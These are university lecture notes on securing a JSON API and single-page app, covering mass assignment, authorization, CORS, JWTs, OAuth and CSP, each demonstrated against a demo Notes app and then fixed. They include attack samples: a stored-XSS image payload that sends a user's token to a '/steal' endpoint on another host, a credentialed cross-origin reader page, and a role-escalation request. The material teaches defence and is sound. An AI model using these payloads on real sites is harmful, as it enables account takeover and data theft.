# What this lecture is about

This lecture is called **Securing APIs and SPAs**, and its subtitle lists the main topics: trust boundaries, [[CORS]], [[JWT|JWTs]] and [[OAuth]]. It looks at a [[Single-Page Application|single-page app]] (SPA) that talks to a JSON [[REST API|API]], attacks it the way a normal user could, and then fixes each hole on the server.

By the end you should be able to:

- explain why an API must **never trust the client**, and bypass a UI with DevTools and `curl`
- prevent **mass assignment** and **data exposure** with input and output schemas
- enforce **function-level** and **object-level** [[Authorization|authorization]] on the server
- explain the **[[Same-Origin Policy]]**, configure CORS safely, and say what CORS does *not* protect
- describe the structure of a JWT and compare JWTs with **sessions**
- choose where to store a token and explain the trade-offs
- trace the OAuth **authorization code flow**
- add **defence in depth**: [[Content Security Policy|CSP]], rate limiting and safe error handling

```mermaid
mindmap
  root((Securing APIs and SPAs))
    Never trust the client
      Trust boundary
      Bypassing the UI
      Secrets in the front end
    Data in, data out
      Mass assignment
      Excessive data exposure
      Input and output schemas
    Authorization
      Function level
      Object level
    CORS
      Same-Origin Policy
      Preflight
      Origin allowlist
    Sessions vs tokens
      JWT structure
      Token storage
      Revocation and refresh
    OAuth
      Authorization code flow
      state and PKCE
    Defence in depth
      Escaping and CSP
      Rate and size limits
      Safe errors
      Dependencies
```

## Where we are and where we're going

Earlier courses already covered some of the building blocks:

| Course | Topics already seen |
|---|---|
| CSD214 | [[Sessions]], password [[Password Hashing\|hashing]], [[CSRF]], [[XSS]], [[IDOR]], MVC frameworks |
| CSD217 | [[Express]] APIs, `fetch`, [[Zod]] validation, [[Lit]] components |

See also [[Week 10 - What is Authentication]] and [[Week 11 - CSRF (Cross-Site Request Forgery)]].

This lecture moves to **single-page apps that call a JSON API**. Two facts drive everything else:

- The front end is just [[JavaScript]] running on *someone else's computer*.
- The API is a public door, and **anyone can knock** on it.

## The demo app: Notes

The whole lecture uses one small app. It has these endpoints:

| Endpoints | Who should use them |
|---|---|
| `POST /api/login`, `/api/logout` | anyone |
| `GET`, `PATCH /api/me` | you: your own profile |
| `GET /api/notes`, `/api/notes/:id` | your notes + **public** notes |
| `POST /api/notes` | any logged-in user |
| `GET /api/users`, `DELETE /api/users/:id` | **admins only** |

- The code lives in `lecture-code/lectures/lecture-6`, in steps `01` to `06`. Each step fixes more holes.
- The same API has two front ends: `lit.html` and `react.html`.
- There are three users: `alice`, `bob` (our attacker) and `admin`.

# The client can't be trusted

Your API's clients include *everyone*. Your own Lit app is only one of many programs that can send requests to it.

## The trust boundary

A **[[Trust Boundary|trust boundary]]** is the line between code you control and code you don't. The slide shows it like this:

```mermaid
flowchart LR
    subgraph U["Anyone's computer: attacker-controlled"]
        A1["curl / scripts"]
        A2["Our Lit / React app"]
        A3["DevTools console"]
        A4["Another web page"]
    end
    subgraph S["Our server: trusted"]
        API["Express API: validate, authenticate, authorize"]
        DB[("Database")]
    end
    A1 --> API
    A2 --> API
    A3 --> API
    A4 --> API
    API --> DB
```

- Everything on the left is **controlled by the user**, or by an attacker.
- Our Lit app is just **one** client. The server should check every request **as if it came from `curl`**.

> [!important] Security lives on the server
> Validation, [[Authentication|authentication]] and authorization all have to happen in the Express API. Anything the browser does can be skipped or changed.

## Bypassing the UI

The UI only ever sends sensible requests, but anyone can send other ones:

- **DevTools > Network**: right-click a request, choose **Copy as fetch** or **Copy as cURL**, then edit it and send it again.
- **DevTools > Console**: call `fetch()` directly. The request goes out with the page's cookies, so it is logged in as you.
- **[[curl]] or a script**: any method, any headers, any body.

```js
// Typed into the DevTools console while logged in as bob.
// The UI never sends "role", but nothing stops us from sending it.
await fetch('/api/me', {
  method: 'PATCH',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ displayName: 'Bob', role: 'admin' }),
});
```

## These are UX, not security

These things help honest users. They do not stop anyone:

- a hidden admin panel, or a disabled button
- client-side validation

> [!warning] Common misconception
> "The button is disabled, so nobody can delete users." The button only lives in the page. The endpoint behind it still accepts requests from `curl`. Client-side validation is still useful because it gives fast feedback, but the server has to validate again.

## Secrets in the front end

- Everything sent to the browser is **public**. Users can read it with view source, the Sources tab and the Network tab.
- An API key in front-end code **isn't secret**, even if the code is minified.
- Secrets live on the **server**, in a `.env` file, which is **never** committed to [[Git]].
- If the browser needs a secret API, **proxy** the call through your own server. The browser calls your server, and your server adds the key and calls the other API.

> [!important] If the browser can read it, so can the user.

```js
// Proxy example: the browser calls /api/weather, the key never leaves the server
app.get('/api/weather', requireAuth, async (req, res) => {
  const r = await fetch(`https://weather.example.com/today?key=${process.env.WEATHER_KEY}`);
  res.json(await r.json());
});
```

## Demo: playing Bob

The slide runs a script, `attacks.sh`, against step 1 of the demo while logged in as Bob, an ordinary user:

```text
$ sh attacks.sh                                  # against step 1
### 2. What does the server tell me about myself?
{"id":2,"username":"bob","role":"user","salt":"2448ac94...",
 "passwordHash":"a0044293...", ...}
### 3. The admin panel is hidden in the UI. Is the admin API?
[{"id":1,"username":"alice",...,"passwordHash":"2f434a02..."}, ...]   → 200
### 4. IDOR: note 1 is alice's PRIVATE note
{"id":1,"body":"My locker combination is 12-34-56.", ...}           → 200
### 6. Mass assignment: the UI only sends displayName and bio...
{"id":2,"username":"bob","role":"admin", ...}                         → 200
```

Each line is a different bug:

| Attack | What went wrong | Fixed in section |
|---|---|---|
| 2 | `/api/me` returns the salt and password hash | [[#Excessive data exposure]] |
| 3 | The admin API answers a normal user | [[#Function-level authorization]] |
| 4 | Bob reads Alice's private note by changing the id | [[#Object-level authorization]] |
| 6 | Bob makes himself admin | [[#Mass assignment]] |

Bob used **no hacking tools**, only plain [[HTTP]] with an ordinary user's login.

# Data in, data out

The goal is to control **which properties** cross the trust boundary, in both directions. Two questions to ask about every endpoint:

- Can a non-admin user set `role` to `admin`? That is **mass assignment** (data coming in).
- Can a user see another user's `passwordHash`? That is **excessive data exposure** (data going out).

## Mass assignment

```js
app.patch('/api/me', requireAuth, (req, res) => {
  Object.assign(req.user, req.body);   // copies EVERY property
  res.json(req.user);
});
```

```bash
curl -X PATCH .../api/me -H "Content-Type: application/json" \
     -d '{"displayName":"Bob","role":"admin"}'
```

> [!note] Definition
> **[[Mass Assignment]]** is binding raw request data straight onto a model. Whatever properties the client names get copied, including ones it should never control.

`Object.assign` is only one way to do it. These are the same bug:

- `{ ...req.body, ownerId }`
- `User.update(req.body)`
- `new Order(req.body)`

The attacker can set any property the client names: `role`, `ownerId`, `price`, `verified`, and so on.

## Fix: a strict input schema

```js
const profileSchema = z.strictObject({
  displayName: z.string().trim().min(1).max(50),
  bio: z.string().trim().max(500),
}).partial();                          // PATCH: each one optional

app.patch('/api/me', requireAuth, validateBody(profileSchema), (req, res) => {
  Object.assign(req.user, req.body);   // safe: only displayName and bio
  res.json(publicUser.parse(req.user));
});
```

- `validateBody` runs Zod's `safeParse`. If parsing fails it responds with `400`. If it succeeds it **replaces `req.body` with the parsed data**, so the handler only ever sees validated fields.
- `.partial()` makes every field optional, which suits `PATCH` (you can update only the bio, for example).
- This is an **[[Allowlist|allowlist]]**: you name what is allowed, not what is forbidden. A blocklist like "remove `role`" breaks the day someone adds a new sensitive field.

The slide doesn't show the code of `validateBody`. From its description, it would look roughly like this:

```js
function validateBody(schema) {
  return (req, res, next) => {
    const result = schema.safeParse(req.body);
    if (!result.success) {
      return res.status(400).json({ error: 'Invalid input' });
    }
    req.body = result.data;   // only the parsed, allowed properties
    next();
  };
}
```

## Unknown properties in Zod

What happens when the client sends `{ "role": "admin" }`?

| Schema | `{ "role": "admin" }` | Use for |
|---|---|---|
| `z.strictObject({...})` | **rejected**: `400` | input, when you want to tell the client it's wrong |
| `z.object({...})` | silently **stripped** | input, if you prefer to be lenient; **output** |

- Either one stops mass assignment, because `role` never reaches the handler.
- The danger is code that **skips the schema** entirely, like `Object.assign(user, req.body)`.

## Excessive data exposure

```js
app.get('/api/me', requireAuth, (req, res) => {
  res.json(req.user);          // salt, passwordHash, createdAt, ...
});
```

- The UI only **shows** the display name, so nobody notices the extra fields.
- The **Network tab** shows everything the server sent.
- This is common in lists and nested objects. In the demo, each note included its owner's **whole** user object.

> [!warning] "The front end filters it out" is not a defence
> If the data is in the response, the user has it, whether or not the page displays it.

## Fix: an output schema

```js
const publicUser = z.object({   // z.object STRIPS unlisted properties
  id: z.number(),
  username: z.string(),
  displayName: z.string(),
  bio: z.string(),
  role: z.string(),
});

res.json(publicUser.parse(req.user));
```

- If someone adds an `ssn` field to the user next year, it **still** can't leak, because the output schema only lets listed fields through.
- An output schema is also called a **[[DTO]]** (data transfer object) or a **serializer**.

> [!tip] Remember the pair
> Strict input schema on the way in, output schema on the way out. Both are allowlists.

# Authorization

> [!note] Two different questions
> - **[[Authentication]]**: *who are you?*
> - **[[Authorization]]**: *may you do this?*

The slide's question: "The admin panel is hidden. Is the admin API?" Hiding the panel is UX. Protecting the API is authorization.

## Function-level authorization

```js
function requireRole(role) {
  return (req, res, next) => {
    if (req.user.role !== role) {
      return res.status(403).json({ error: 'Forbidden' });
    }
    next();
  };
}

app.get('/api/users', requireAuth, requireRole('admin'), listUsers);
app.delete('/api/users/:id', requireAuth, requireRole('admin'), removeUser);
```

- **Function-level authorization** asks: may **this kind of user** call **this endpoint**?
- `requireRole` is a [[Middleware|middleware]] factory. You call it with a role and it returns a middleware.
- The order matters: `requireAuth` runs first so `req.user` exists.

| Status | Meaning |
|---|---|
| `401` Unauthorized | Who are you? (not logged in) |
| `403` Forbidden | We know who you are, but no. |

## Object-level authorization

```js
const canRead = (user, note) => note.ownerId === user.id || note.public;

app.get('/api/notes/:id', requireAuth, (req, res) => {
  const note = notes.find(n => n.id === Number(req.params.id));
  if (!note || !canRead(req.user, note)) {
    return res.status(404).json({ error: 'Note not found' });
  }
  res.json(toPublicNote(note));
});
```

- **Object-level authorization** asks: may this user touch **this object**? Missing this check is [[IDOR]] (Insecure Direct Object Reference), which you saw in the authentication lecture.
- Keep the rule in **one** function (`canRead`) and use it from every endpoint, so the list endpoint and the single-note endpoint can't disagree.
- Respond `404`, not `403`. A `403` would confirm that note 1 exists, which already tells the attacker something.
- `toPublicNote` is an output schema for notes, so the owner's full user object doesn't leak.

```mermaid
flowchart TD
    R(["Request arrives"]) --> A{"Logged in? (requireAuth)"}
    A -->|No| E401["401"]
    A -->|Yes| B{"Right role for this endpoint? (requireRole)"}
    B -->|No| E403["403"]
    B -->|Yes| C{"Body matches input schema? (validateBody)"}
    C -->|No| E400["400"]
    C -->|Yes| D{"May touch this object? (canRead)"}
    D -->|No| E404["404"]
    D -->|Yes| O["Respond through output schema"]
```

> [!tip] Reading the diagram
> This combines the checks from the lecture into one request pipeline. Not every endpoint needs every step (for example, `POST /api/notes` has no existing object to check), but each check maps to one status code.

# Cross-Origin Resource Sharing (CORS)

## The Same-Origin Policy

An **origin** is **scheme + host + port**. Compared with `http://localhost:3000`:

| URL | Same origin? | Same site? |
|---|---|---|
| `http://localhost:3000/api/me` | yes | yes |
| `http://localhost:4000` | no: port | yes |
| `https://localhost:3000` | no: scheme | no |
| `http://127.0.0.1:3000` | no: host | no |

The path (`/api/me`) is not part of the origin. A **site** is looser than an origin: it ignores the port, so `localhost:4000` and `localhost:3000` are the same site but different origins.

> [!note] What the Same-Origin Policy does
> - A page may **send** requests anywhere: forms, `<img>`, `fetch`.
> - It may only **read** responses from **its own origin**.
>
> That's why [[CSRF]] works: sending is allowed, and cookies go along with the request.

## CORS relaxes the rule

**Cross-Origin Resource Sharing** lets the server say which other origins may **read** its responses. It does this with response headers:

```http
Access-Control-Allow-Origin: http://localhost:5173
Access-Control-Allow-Credentials: true          # cookies allowed too
Access-Control-Allow-Methods: GET, POST, PATCH, DELETE
Access-Control-Allow-Headers: Content-Type, Authorization
```

- The **browser** enforces CORS. The server only sends the headers.
- `curl`, Postman and other servers ignore CORS entirely.
- No CORS headers means the browser hides the response from the page. The request may still have reached the server.

> [!warning] Common misconception
> CORS is a browser rule about who may *read* responses. It does not block requests to your server, and it does nothing against `curl`.

## Preflight requests

Some cross-origin requests are sent straight away. Others make the browser ask the server first, with an `OPTIONS` request called a **[[Preflight Request|preflight]]**.

- **Simple** requests (`GET`, form `POST`) go straight out.
- JSON bodies, `PATCH` / `DELETE` and custom headers are **preflighted**.

```mermaid
sequenceDiagram
    participant P as Page (localhost:5173)
    participant B as Browser
    participant A as API (localhost:3000)
    P->>B: fetch POST /api/notes (JSON)
    Note over B,A: Not a "simple" request, so ask first
    B->>A: OPTIONS /api/notes, Origin: http://localhost:5173, Access-Control-Request-Method: POST
    A-->>B: 204, Access-Control-Allow-Origin: http://localhost:5173, Access-Control-Allow-Methods: POST
    B->>A: POST /api/notes (the real request)
    A-->>B: 201 + Access-Control-Allow-Origin
    B-->>P: response (readable)
```

## The CORS error trap

A very common mistake: you see a CORS error in the console and "fix" it by allowing everything.

```js
// Step 1: "I got a CORS error, so I allowed everything"
app.use((req, res, next) => {
  res.set('Access-Control-Allow-Origin', req.get('Origin') ?? '*');
  res.set('Access-Control-Allow-Credentials', 'true');
  // ...
});
// or, with the cors package:
app.use(cors({ origin: true, credentials: true }));
```

- This **reflects any origin back, with cookies**. Whatever `Origin` the request has, the server echoes it as allowed.
- Any page the user visits can then call our API **as them** and **read** the result.
- Browsers refuse `*` together with credentials, so people **reflect** the origin instead. That gets past the browser's check and removes the protection the check was there for.

## Demo: the evil page

```js
// evil/index.html, on http://localhost:4000
const response = await fetch('http://localhost:3000/api/me', {
  credentials: 'include',            // send the user's cookies
});
out.textContent = await response.text();
```

| API | What the evil page sees |
|---|---|
| Step 1: reflects | `200 {"id":1,"username":"alice",...}` |
| Step 4: allowlist | `TypeError: Failed to fetch` |

With the reflecting config, Alice visits the evil page and it reads her profile. With an allowlist, the browser blocks the evil page from reading the response.

## Fix: an allowlist

```js
const allowedOrigins = new Set(['http://localhost:5173']);
app.use((req, res, next) => {
  const origin = req.get('Origin');
  res.set('Vary', 'Origin');
  if (origin && allowedOrigins.has(origin)) {
    res.set('Access-Control-Allow-Origin', origin);
    res.set('Access-Control-Allow-Credentials', 'true');
    // ...
  }
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  next();
});
```

- Only origins in the `Set` get CORS headers. Everyone else gets none, so the browser hides the response.
- `Vary: Origin` tells caches that the response depends on the `Origin` header, so a cached response for one origin isn't reused for another.
- `OPTIONS` requests (preflights) are answered with `204` right away.
- If the front end and API share the **same origin**, you need **no CORS at all**.
- In real projects, use the `cors` package with an explicit `origin` list.

```js
app.use(cors({ origin: ['http://localhost:5173'], credentials: true }));
```

## What CORS doesn't do

- It doesn't stop **requests**. A simple `POST` from another page still **runs** on the server.
  - So CSRF defences still matter: `SameSite` cookies, CSRF tokens, requiring JSON.
- It doesn't stop `curl` or scripts, so authorization still matters.
- **[[SameSite Cookies|SameSite]]** is about **sites**, not origins:
  - `localhost:4000` is same-*site* as `localhost:3000`, so `Lax` cookies are sent.
  - In production this is like a hacked `blog.example.com` attacking `app.example.com`.
- Simplest setup: serve the front end and the API from **one origin**.

# Sessions vs tokens

[[HTTP]] is **stateless**: each request stands alone. So how does the server remember who the user is? There are two main answers: sessions and tokens.

## Recap: sessions

```js
const sessions = new Map();               // session id -> user id

const id = randomBytes(32).toString('base64url');
sessions.set(id, user.id);
res.cookie('sid', id, { httpOnly: true, sameSite: 'lax', secure: true });
```

- The cookie holds a **meaningless** random id. The server looks it up to find the user.
- Sessions are **stateful**: the server remembers every session.
- **Logout** deletes the session. It's over everywhere, immediately.
- With several servers, they need a **shared** session store (for example [[Redis]]).

## JSON Web Tokens

With a **[[JWT]]**, the token *is* the data. It has three parts, `header.payload.signature`, and each part is **base64url-encoded**.

```text
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwic3ViIjoiMSIsImV4cCI6MTc5NjY3Nzc0OH0.STRU5aZq...

{ "alg": "HS256" }                                      header
{ "username": "alice", "sub": "1", "exp": 1796677748 }  payload: the "claims"
HMAC-SHA256(header + "." + payload, secret)             signature
```

- JWTs are **stateless**: the server checks the signature, with no lookup.
- Standard **claims**:

| Claim | Meaning |
|---|---|
| `sub` | subject (who the token is about, usually the user id) |
| `iat` | issued at (a Unix timestamp) |
| `exp` | expires (a Unix timestamp) |

## JWTs are signed, not encrypted

```js
const [header, payload, signature] = token.split('.');
JSON.parse(atob(payload.replaceAll('-', '+').replaceAll('_', '/')));
// { username: 'alice', sub: '1', iat: 1796676848, exp: 1796677748 }
```

Two lines of code decode the payload with no secret. (The `replaceAll` calls turn base64url back into normal base64 so `atob` can read it.) In this example `exp - iat` is 900 seconds, so the token lasts 15 minutes.

- **Anyone** holding the token can read the payload. Try pasting one into [jwt.io](https://jwt.io).
- Never put secrets in it: no passwords, no personal data you wouldn't show the user.
- The signature stops **changes**. Edit one byte and verification fails.
- Whoever has the **secret** can mint a token for **any** user.

> [!warning] Signed is different from encrypted
> A signature proves the token wasn't changed. It doesn't hide the contents.

## Signing and verifying with `jose`

Signing:

```js
const token = await new SignJWT({
    username: user.username,
  })
  .setProtectedHeader({ alg: 'HS256' })
  .setSubject(String(user.id))
  .setIssuedAt()
  .setExpirationTime('15m')
  .sign(jwtSecret);
```

Verifying:

```js
const { payload } = await jwtVerify(
  token,
  jwtSecret,
  { algorithms: ['HS256'] }
);
```

- `jwtVerify` **throws** on a bad signature or an expired token, so wrap it in `try`/`catch` (or let your error handler return `401`).
- **Pin `algorithms`**: the server chooses the algorithm, not the token. Some libraries have accepted `"alg": "none"`, which means "no signature", so an attacker could write any payload.
- The secret should be long, random, and kept in `.env`.

## Storing the token

| | `localStorage` + `Bearer` header | `HttpOnly` cookie |
|---|---|---|
| Can page JavaScript read it? | **yes**, and so can XSS | no |
| Sent automatically? | no: your code adds it | yes, to its own site |
| CSRF risk? | no | yes: use `SameSite` |
| Calling other domains | easy | needs CORS + credentials |

- Many tutorials use `localStorage` because it's easy.
- It's usually better to put the token in an `HttpOnly`, `SameSite` cookie.

## Token stealing with XSS

Suppose Bob posts this public note, then Alice opens her note board:

```html
Free pizza in the lounge!
<img src=x hidden onerror="fetch('/api/me').then(r => r.text()).then(me =>
  new Image().src = 'http://localhost:4000/steal?d=' +
                    encodeURIComponent(localStorage.token || me))">
```

The image `x` fails to load, so `onerror` runs Bob's JavaScript inside Alice's page.

- If the JWT is in `localStorage`, the evil server gets Alice's **token**. Bob can use it from his own machine until it expires.
- If the JWT is in an `HttpOnly` cookie, the script can't read the token. **But** the script still runs in Alice's page, so it can call the API as Alice and send the *result* out. You still have to fix the XSS itself (and use `SameSite` cookies and CSRF tokens).

> [!important] HttpOnly stops theft, not abuse.

## The revocation problem

```text
### JWT: log out, then use the same token again
$ POST /api/logout     → HTTP 204
$ GET /api/me          → HTTP 200   {"id":2,"username":"bob",...}
```

- The server keeps no record of tokens, so it **can't forget one**. Logout only deletes the browser's copy.
- A stolen token works until `exp`.
- Common fixes, each with a cost:
  - **short-lived** access tokens + a **refresh token** (next section)
  - a server-side **deny list**... which is a session store again

## Refresh tokens

```mermaid
sequenceDiagram
    participant B as Browser
    participant A as API
    participant S as Refresh store
    B->>A: POST /api/login (username, password)
    A->>S: save R1
    A-->>B: A1 (15 min) + HttpOnly cookie R1 (7 days)
    B->>A: GET /api/notes (Bearer A1)
    A-->>B: 200 (signature checked, no lookup)
    Note over B,A: ...15 minutes later...
    B->>A: GET /api/notes (Bearer A1)
    A-->>B: 401 token expired
    B->>A: POST /api/refresh (cookie R1)
    A->>S: R1 still valid? Replace it with R2
    A-->>B: A2 + cookie R2
    B->>A: retry GET /api/notes (Bearer A2)
```

The user gets two tokens. The **access token** (A1) is a short-lived JWT used on every request. The **refresh token** (R1) lives longer, sits in an `HttpOnly` cookie, and is only used to get a new access token.

## What refresh tokens buy

- **Logout works again**: delete the refresh token from the store.
  - ...but a stolen **access token** still works until `exp` (15 minutes, not days).
- The store is **server state again**, but you look it up once per refresh, not once per request.
- **Rotation**: every refresh replaces the refresh token (R1 becomes R2).
  - If an **old** one comes back, it was stolen, so revoke the whole chain.
- **Not an XSS fix**: a payload running in the page can call `/api/refresh` too.
- Hard to get right, so **use a library** or a provider (as with OAuth).

## Sessions vs JWTs

| | Session cookie | JWT |
|---|---|---|
| Server state | a session store | none (just a key) |
| Logout / revoke | immediate | wait for `exp` |
| Many servers | shared store needed | any server with the key |
| Other services | they must call you | they can verify it themselves |
| Changes (role, deleted user) | seen at once | stale until `exp`, unless you look up |

- For **your SPA + your API**, sessions are simpler and easier to secure.
- JWTs are most useful **between services**.
- Neither is the "newer, better" choice. You're picking **trade-offs**.

# OAuth: "Log in with GitHub"

OAuth lets users log in with an account they **already have**.

## OAuth 2.0 and OpenID Connect

- **[[OAuth|OAuth 2.0]]** is **delegated authorization**: "let this app read my GitHub profile".
  - The user grants an app an **access token** with limited **scopes** (permissions).
- **[[OpenID Connect]] (OIDC)** adds **authentication** on top: an **ID token** that says who logged in.
- The app **never sees** the user's password.
- The provider handles passwords, 2FA, resets and lockouts.

## The authorization code flow

Set up once: register our app on GitHub to get a `client_id` and a client secret (stored in `.env`).

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Our server
    participant G as GitHub
    B->>S: GET /auth/github/login
    Note over S: make state, a new random value
    S-->>B: redirect to GitHub (client_id, state) + cookie
    B->>G: log in, click "Authorize"
    G-->>B: redirect to our callback (code, same state)
    B->>S: GET /auth/github/callback (code, state) + cookie
    Note over S: state in URL = state in cookie? If not, 400
    Note over S,G: Back channel: server to server
    S->>G: code + client secret
    G-->>S: access token
    S->>G: GET /user (access token)
    G-->>S: id, login, avatar
    S-->>B: our own session or JWT cookie
```

Step by step:

1. The user clicks "Log in with GitHub". Our server creates a random `state`, saves it in a cookie, and redirects the browser to GitHub with our `client_id` and the `state`.
2. The user logs in on GitHub and clicks **Authorize**.
3. GitHub redirects back to our callback URL with a short-lived `code` and the same `state`.
4. Our server checks that the `state` in the URL matches the one in the cookie. If not, it responds `400`.
5. Our server sends the `code` + client secret directly to GitHub and gets an **access token**.
6. Our server uses the access token to ask GitHub for the user's id, login and avatar.
7. Our server logs the user in with **its own** session or JWT cookie.

## Why the code dance?

| Channel | What travels on it | Safety |
|---|---|---|
| **Front channel** | browser redirects | visible, easy to tamper with |
| **Back channel** | our server to GitHub | carries the **client secret** and the **access token** |

- The `code` travels on the front channel, but it's short-lived and useless **without the secret**, which only our server has.
- `state` is a random value our server puts in **both** a cookie and the redirect URL. The callback checks they **match**.
  - This proves **this browser** started the login. Without it, an attacker could send you to our callback with **their** code and log you into their account. That attack is called **login CSRF**.
- **[[PKCE]]** is a one-time secret for apps that can't keep a secret, like SPAs and mobile apps.
- After the callback, it's **your** session or JWT again. Everything from the earlier sections still applies.

## OAuth in practice

- **Use a library** (Arctic, Passport, Auth.js) or a **provider** (Auth0, Clerk, Firebase Auth).
- **Register your app** with the provider (e.g. GitHub > Settings > Developer settings > OAuth Apps). You get:
  - a **client ID**: public, it goes in the redirect URL
  - a **client secret**: server only, in `.env`. Never in front-end code or Git.
  - the **exact** callback URLs it may redirect to
- Ask for the **fewest scopes** you need.
- Always **check `state`**.

# Defence in depth

**[[Defence in Depth]]** means you assume **one layer will fail**. The slide's question: if an XSS bug slips through, what else could stop the attack?

## XSS in Lit and React

```js
html`<div>${note.body}</div>`                          // Lit: escaped ✓
<div>{note.body}</div>                                 // React: escaped ✓

html`<div>${unsafeHTML(note.body)}</div>`              // Lit: raw HTML ✗
<div dangerouslySetInnerHTML={{ __html: note.body }} /> // React: raw HTML ✗
```

- [[Lit]] and [[React]] both **escape by default**: the note's `<img onerror=...>` shows up as text instead of running. The escape hatches have scary names on purpose.
- Need formatting? Use **[[Markdown]]**, or **sanitize** the HTML with a library like DOMPurify.
- Also check user-supplied URLs. `href="javascript:..."` runs code when clicked.
- Input validation didn't help here: Bob's payload was a **valid string**. XSS has to be fixed when you *output* the data.

## Content Security Policy

```js
const nonce = (req, res) => `'nonce-${res.locals.cspNonce}'`;
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      scriptSrc: [nonce, "'strict-dynamic'"],
      connectSrc: ["'self'"],
    },
  },
}));
```

- **[[Content Security Policy]]** (CSP) is a response header listing **where** scripts, `fetch` calls and images may come from.
- `scriptSrc` with a **nonce** (a random value made for each response) means only `<script>` tags carrying that nonce can run. `'strict-dynamic'` lets those trusted scripts load others.
- `connectSrc: 'self'` limits `fetch` to our own origin.
- Inline handlers like `onerror="..."` are blocked, so Bob's XSS note **doesn't run**, even if escaping failed somewhere.
- `helmet` also sets a dozen other security headers.

## Rate limits and size limits

```js
import { rateLimit } from 'express-rate-limit';

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 5,
  skipSuccessfulRequests: true,
});
app.post('/api/login', loginLimiter, ...);
app.use(express.json({ limit: '10kb' }));
```

```text
password: 401   123456: 401   qwerty: 401   letmein: 401   alice: 401   alice123: 429
```

- `windowMs: 15 * 60 * 1000` is 15 minutes in milliseconds. `limit: 5` allows 5 failed attempts in that window.
- `skipSuccessfulRequests: true` means successful logins don't count toward the limit.
- In the output, the first five wrong guesses get `401`. The sixth guess gets **`429` Too Many Requests**, so the server doesn't even check it.
- `express.json({ limit: '10kb' })` rejects huge request bodies.
- Together they slow **password guessing** and stop **resource exhaustion**.

## Errors leak information

```text
$ curl -X POST .../api/login -H "Content-Type: application/json" -d '{"username":'
<pre>SyntaxError: Unexpected end of JSON input<br> at JSON.parse ...
    at parse (/home/rmartin/.../lecture-6/node_modules/body-parser/...
```

A broken JSON body made the server answer with a **stack trace**, showing a home folder path and the library it uses.

```js
app.use((err, req, res, next) => {        // 4 parameters: an error handler
  console.error(err);                     // the details go to OUR log
  const status = err.status ?? 500;
  res.status(status).json({
    error: err.expose ? err.message : 'Something went wrong',
  });
});
```

- Express treats middleware with **4 parameters** as an error handler.
- Full details go to the server log. The client gets a generic message, unless the error is marked safe to show (`err.expose`).
- Stack traces reveal paths, libraries and versions, which help an attacker find known bugs.
- Express hides them when `NODE_ENV=production`, but don't rely on that.

## Your dependencies are your code

- `npm audit` lists known vulnerabilities in your dependency tree.
- Commit `package-lock.json`, so every install gets the **same** versions.
- Fewer dependencies means fewer things to trust.
- Pin CDN versions: `lit@3.3.1`, not `lit`.
- Watch for **typosquats**, fake packages with near-miss names like `expresss` or `lodahs`.

# The OWASP API Security Top 10

The **[[OWASP]] API Security Top 10** (2023) is a list of the most common API security risks. This lecture covered these:

| OWASP API (2023) | Covered today by |
|---|---|
| **API1** Broken Object Level Authorization | `canRead`: IDOR |
| **API2** Broken Authentication | sessions, JWTs, rate limits |
| **API3** Broken Object Property Level Authorization | input and output schemas |
| **API4** Unrestricted Resource Consumption | rate and size limits |
| **API5** Broken Function Level Authorization | `requireRole` |
| **API8** Security Misconfiguration | CORS, headers, error messages |

> [!tip] API3 groups two bugs
> "Object property level" covers both mass assignment (writing a property you shouldn't) and excessive data exposure (reading a property you shouldn't).

# Key takeaways

> [!important] Summary
> - **The client is not yours.** Validate, authenticate and authorize every request on the server.
> - **Allowlist** what comes in and what goes out: strict input schemas, output schemas.
> - Check **who** may call each endpoint, and **which objects** they may touch.
> - **CORS** relaxes the Same-Origin Policy. It doesn't protect your server. Allowlist origins, or serve from one origin and need none.
> - A **JWT** is signed, not encrypted, and hard to revoke. **Sessions** are often simpler.
> - Keep tokens out of JavaScript's reach: `HttpOnly` cookies.
> - **OAuth** delegates login. The code flow keeps secrets on the server.
> - Layer your defences: escaping, **CSP**, rate limits, quiet errors, audited dependencies.

# Exercises

### Exercise 1 (Direct application): Pick the status code

For each request to the Notes API, give the status code the server should return and name the check that produces it.

1. A request to `GET /api/users` with no session cookie.
2. Bob (role `user`) calls `DELETE /api/users/1`.
3. Bob calls `GET /api/notes/1`, and note 1 is Alice's private note.
4. Bob sends `PATCH /api/me` with body `{"displayName":"Bob","role":"admin"}` and the route uses `z.strictObject`.
5. Bob's sixth wrong password attempt within 15 minutes on `POST /api/login`.

> [!success]- Answer key
> 1. **401**, from `requireAuth`. The server doesn't know who is asking.
> 2. **403**, from `requireRole('admin')`. The server knows it's Bob, and Bob isn't an admin. This is function-level authorization.
> 3. **404**, from the `canRead` check. Bob isn't the owner and the note isn't public. The slides use 404 instead of 403 so the response doesn't confirm that note 1 exists.
> 4. **400**, from `validateBody`. A strict object rejects unknown properties like `role`. (With `z.object`, the request would succeed and `role` would be silently stripped.)
> 5. **429**, from `loginLimiter`. The limit is 5 failed attempts per 15-minute window, so the sixth is refused before the password is even checked.

### Exercise 2 (Direct application): Same origin or not?

Your app runs at `https://app.example.com`. For each URL, say whether it's the same origin, and if not, which part differs.

1. `https://app.example.com/api/notes`
2. `http://app.example.com`
3. `https://app.example.com:8443`
4. `https://api.example.com`

> [!success]- Answer key
> An origin is scheme + host + port. HTTPS uses port 443 by default.
> 1. **Same origin.** The path doesn't count.
> 2. **Different**: scheme (`http` vs `https`).
> 3. **Different**: port (8443 vs the default 443).
> 4. **Different**: host (`api.` vs `app.`). It's still the same *site* (`example.com`), which matters for `SameSite` cookies: a `Lax` cookie for `app.example.com` would still be sent on requests started by pages on `api.example.com`. That's the "hacked `blog.example.com`" case from the slides.

### Exercise 3 (Direct application): What's wrong with this payload?

A teammate signs JWTs with this payload:

```json
{ "sub": "7", "email": "carla@example.com", "password": "hunter2", "role": "admin", "exp": 1796677748 }
```

They say: "It's fine, the token is signed so nobody can read it." What's wrong with the reasoning, and what would you change?

> [!success]- Answer key
> JWTs are **signed, not encrypted**. Each part is only base64url-encoded, so anyone holding the token can decode the payload (with `atob`, or by pasting it into jwt.io) and read the password and email. The signature only stops someone from **changing** the payload, for example from editing `role` to `admin` on their own token.
>
